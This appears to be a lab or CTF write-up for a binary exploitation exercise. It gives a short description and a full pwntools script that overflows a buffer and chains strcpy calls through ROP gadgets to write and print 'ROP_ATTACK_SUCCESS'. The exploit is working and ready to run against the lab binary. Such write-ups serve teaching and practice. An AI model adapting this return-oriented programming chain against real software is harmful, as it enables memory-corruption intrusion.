## Description
We basically have to use the given alphabet string to write the target string. We can't write character by character exactly, but we can use offsets to write a certain substring of the alphabet string `ABCDEFGHIJKLMNOPQRSTUVWXYZ_` into a specific offset of the global buffer using strcpy, then we can null terminate the string so that it matches. It would be tedious to do this by hand, but we can just use a for loop with some indexing logic to generate the ROP chain. 

Then, we can just call puts@plt and pass the start of the buffer as an argument, causing it to print out. 
## Exploit

```python
#!/usr/bin/env python3 

from pwn import *
import os, sys

TARGET = '/home/lab06/puzzle/target'
BIN = '/home/lab06/puzzle/vuln'

print(f'[*] started exploit script for {BIN}')
elf = ELF(BIN)

buf = 0x804c030 # empty rw buffer 
alphabet = 0x804a014
string = "ABCDEFGHIJKLMNOPQRSTUVWXYZ_"

#gadgets
'''
0x0804935d: pop ebx; pop esi; pop ebp; ret;
0x0804901e: pop ebx; ret;
0x0804935e: pop esi; pop ebp; ret;
'''
pop1 = 0x804901e
pop2 = 0x804935e
pop3 = 0x804935d
# functions 

payload = b''
payload += b'A'*(36 - len(payload))
payload += p32(0xdeadbeef) # ebp

TARGET_STRING = 'ROP_ATTACK_SUCCESS'

for i, c in enumerate(TARGET_STRING): 
    payload += p32(elf.plt.strcpy)
    payload += p32(pop2)
    payload += p32(buf+i)
    payload += p32(alphabet + string.index(c))

payload += p32(elf.plt.strcpy)
payload += p32(pop2)
payload += p32(buf+len(TARGET_STRING))
payload += p32(alphabet + len(string))

payload += p32(elf.plt.puts)
payload += p32(pop1)
payload += p32(buf)

payload += p32(elf.plt.exit)
payload += p32(pop1)
payload += p32(0xffffffff)

ENV={}
ARGS=[TARGET]

io = process(ARGS, env=ENV)
io.sendline(payload)

io.interactive()
```
